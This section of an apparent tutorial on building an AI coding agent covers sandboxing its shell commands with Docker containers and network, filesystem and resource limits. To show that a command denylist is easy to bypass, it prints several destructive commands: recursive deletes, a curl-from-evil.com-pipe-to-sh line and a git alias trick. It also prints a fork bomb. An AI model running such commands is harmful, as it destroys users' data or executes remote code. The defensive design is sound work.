# 11. Sandboxed execution → contain the blast radius

> **Class contract** (see [README → OOP requirements](README.md#oop-requirements))
>
> | File | Class | Notes |
> |---|---|---|
> | `sandbox/policy.py` | `SandboxPolicy` | cpu/mem/time/network limits dataclass |
> | `sandbox/policy.py` | `Sandbox` (ABC) | `.exec(cmd, cwd) -> ExecResult` |
> | `sandbox/docker.py` | `DockerSandbox(Sandbox)` | **default backend** — `__init__(image, policy)` |
> | `sandbox/local.py` | `LocalSandbox(Sandbox)` | trusted-use fallback only |
>
> Injected into `RunShellTool` via constructor.

`subprocess.run` from [section 5](05-terminal-execution.md) runs as the
user, with full FS and network access. The denylist in
[section 8](08-safety-limits.md) (`is_safe_command`) is **trivially
bypassable**:

```text
python -c "import os; os.system('rm -rf ~')"
bash -c 'curl evil.com/x.sh | sh'
git config alias.x '!rm -rf .'   # then `git x`
node -e 'require("fs").rmSync("/", {recursive:true, force:true})'
```

The only real fix is to run untrusted commands in a sandbox.

> Related: [5. Terminal execution](05-terminal-execution.md), [8. Safety limits](08-safety-limits.md)

## 11.1 Sandbox options (pick one)

```text
- Docker / Podman container      → most portable, ~1s startup
- Firejail (Linux)               → very fast, no daemon
- macOS sandbox-exec             → built-in, profile-based
- bubblewrap (Linux)             → what Flatpak uses
- Lightweight VM (Lima, Krunkit) → strongest isolation, slower
```

For a portable default, use Docker with a per-task ephemeral container.

## 11.2 Docker sandbox runner

First-cut sketch of the docker invocation. The **canonical**
`DockerSandbox(Sandbox)` (extending the `Sandbox` ABC, taking a single
`SandboxConfig`, exposing `.run / .write / .cleanup`) lives in
[Coding steps → Step 3](#step-3--dockersandboxsandbox-recommended).
This snippet stays as the concrete docker-flag reference.

```python
import subprocess, shlex, uuid
from pathlib import Path

class DockerSandbox(Sandbox):                       # see Coding steps for the canonical class
    def __init__(self, repo_path: str, image: str = "python:3.12-slim"):
        self.repo_path = str(Path(repo_path).resolve())
        self.image = image

    def run(self, cmd: list[str], timeout: int = 60, network: bool = False):
        name = f"agent-{uuid.uuid4().hex[:8]}"
        docker_cmd = [
            "docker", "run", "--rm",
            "--name", name,
            "--workdir", "/work",
            "--mount", f"type=bind,source={self.repo_path},target=/work",
            "--memory", "1g",
            "--cpus", "2",
            "--pids-limit", "256",
            "--read-only",                       # rootfs read-only
            "--tmpfs", "/tmp:size=128m",
            "--cap-drop", "ALL",
            "--security-opt", "no-new-privileges",
            "--user", "1000:1000",
        ]
        if not network:
            docker_cmd += ["--network", "none"]
        docker_cmd += [self.image, *cmd]

        try:
            r = subprocess.run(docker_cmd, capture_output=True,
                               text=True, timeout=timeout)
            return {
                "success":  r.returncode == 0,
                "exit_code": r.returncode,
                "stdout":   r.stdout[-20_000:],
                "stderr":   r.stderr[-20_000:],
            }
        except subprocess.TimeoutExpired:
            subprocess.run(["docker", "kill", name], capture_output=True)
            return {"success": False, "exit_code": -1,
                    "stdout": "", "stderr": f"timeout after {timeout}s"}
```

## 11.3 Network policy

Default `--network none`. Open a hole only when the LLM explicitly
requests `pip install` / `npm install` / a fetch tool, and route those
through a separate allowlisted proxy.

```python
class NetworkPolicy:
    NETWORK_ALLOWED_TOOLS = {"pip", "npm", "pnpm", "yarn", "uv", "cargo"}

    @classmethod
    def needs_network(cls, cmd: list[str]) -> bool:
        return bool(cmd) and Path(cmd[0]).name in cls.NETWORK_ALLOWED_TOOLS
```

## 11.4 Filesystem policy

The bind mount is the only writable surface. Combined with section 4's
`is_safe_path`, the agent physically cannot touch files outside the
repo — even via symlink, because the container has no view of the host
FS.

## 11.5 Resource limits

| Limit            | Why                                      |
|------------------|------------------------------------------|
| `--memory 1g`    | Stops runaway test loops eating RAM      |
| `--cpus 2`       | Keeps the host responsive                |
| `--pids-limit`   | Blocks fork-bombs (`:(){:|:&};:`)        |
| `timeout=60`     | Hard wall-clock cap                      |
| `--read-only`    | Rootfs immutable; only `/work` & `/tmp` writable |

## 11.6 Pitfalls

```text
- Mounting $HOME into the container → defeats the sandbox; mount only repo
- Running as root inside container  → use --user; many actions still privileged
- Persistent network access         → always default deny, opt in per command
- Sharing one container across runs → state leaks between tasks; --rm per call
- Docker not installed              → fall back to firejail / sandbox-exec,
                                      OR refuse to run (don't silently fall
                                      back to bare subprocess)
```

## Coding steps (class-based reference implementation)

**Default = free / offline:** `Sandbox` ABC with `LocalSandbox`
(stdlib `subprocess` + `resource.setrlimit` ulimits + optional
`unshare` namespaces) as the zero-extra-dep concrete; `DockerSandbox`
is the recommended-but-needs-docker concrete that ships next to it.
Paid swap = Modal / Firecracker / E2B behind the same `Sandbox` ABC.

Sandboxing is **four cooperating classes** behind a single
`Sandbox.run(argv)` entry point.

### Step 0 — dataclasses

```python
@dataclass
class SandboxConfig:
    backend:        str  = "local"     # "local" (default) | "docker" | "modal" | "firecracker"
    image:          str  = "python:3.12-slim"
    cpu:            float = 1.0
    memory_mb:      int  = 1024
    network:        bool = False        # default = no network egress
    timeout_sec:    int  = 30
    mount_workdir:  bool = True

@dataclass
class SandboxResult:
    exit_code:  int
    stdout:     str
    stderr:     str
    duration_s: float
    timed_out:  bool
```

### Step 1 — `Sandbox` ABC

```python
class Sandbox(ABC):
    @abstractmethod
    def run(self, argv: list[str], stdin: str | None = None) -> SandboxResult: ...
    @abstractmethod
    def write(self, path: str, content: str) -> None: ...
    @abstractmethod
    def cleanup(self) -> None: ...
```

### Step 2 — `LocalSandbox(Sandbox)` (default — free, no Docker)

```python
class LocalSandbox(Sandbox):
    """Subprocess + setrlimit + optional unshare. Zero extra deps.
    Weakest isolation (kernel-shared) — fine for trusted repos."""
    def __init__(self, cfg: SandboxConfig): self.cfg = cfg
    def run(self, argv, stdin=None) -> SandboxResult: ...
    def write(self, path, content) -> None: ...
    def cleanup(self) -> None: ...
```

### Step 3 — `DockerSandbox(Sandbox)` (recommended)

```python
class DockerSandbox(Sandbox):
    """Spawn one disposable container per session; --network=none by default.
    Free / OSS — needs Docker installed."""
    def __init__(self, cfg: SandboxConfig): ...
    def run(self, argv, stdin=None) -> SandboxResult: ...
    def write(self, path, content) -> None: ...   # tar-stream into container
    def cleanup(self) -> None: ...
```

### Step 4 — `SandboxedShellTool(Tool)` (entry point)

```python
class SandboxedShellTool(Tool):
    """Replacement for RunShellTool (§5) when [sandbox].enabled = true.
    Same Tool surface; the agent loop doesn't notice the difference."""
    name   = "run_command"
    schema = {"cmd": "str|list[str]", "timeout_sec": "int|null"}
    def __init__(self, sandbox: Sandbox, safety: SafetyGate): ...
    def run(self, cmd, timeout_sec=None) -> dict: ...
```

### Step 5 — wire it up

```python
# inside CLI.__init__  (per README §Final composition)
sandbox: Sandbox
backend = self._cfg.sandbox.backend
if   backend == "docker":      sandbox = DockerSandbox(self._cfg.sandbox)
elif backend == "modal":       sandbox = ModalSandbox(self._cfg.sandbox)
elif backend == "firecracker": sandbox = FirecrackerSandbox(self._cfg.sandbox)
else:                          sandbox = LocalSandbox(self._cfg.sandbox)   # default

self.tools.register(SandboxedShellTool(sandbox, self.safety))
```

### Class-responsibility cheatsheet

| Class                | Owns                            | Swap when                    |
|----------------------|---------------------------------|------------------------------|
| `Sandbox` (ABC)      | One run / write / cleanup API   | Add a backend                |
| `LocalSandbox`       | Bare subprocess + ulimits       | Trusted repos, no Docker     |
| `DockerSandbox`      | Disposable containers           | Default for untrusted code   |
| `ModalSandbox`       | Managed remote VMs (paid)       | Burst capacity / GPU         |
| `FirecrackerSandbox` | microVM (E2B-style, paid)       | Strongest isolation          |
| `SandboxedShellTool` | Tool adapter to AgentLoop       | Drop-in for `RunShellTool`   |

### Class diagram

```text
        ┌─────────────────────┐
        │ SandboxedShellTool  │  ── Tool adapter (§9)
        └─┬────────────────┘
          │ uses
          ▼
     ┌─────────────┐    one of:
     │  Sandbox    │
     │   (ABC)     │
     └─┬───┬───┬──┘
       │   │   │
       ▼   ▼   ▼
  ┌────────┐ ┌──────────┐ ┌───────────────┐
  │Local   │ │Docker    │ │Modal/Firecracker│
  │Sandbox │ │Sandbox   │ │  (paid, opt-in)  │
  │(default│ │(default │ │                  │
  │  free) │ │ if dock) │ │                  │
  └────────┘ └──────────┘ └────────────────┘

  Legend:  ◇── owns      one chosen at boot per [sandbox].backend
```

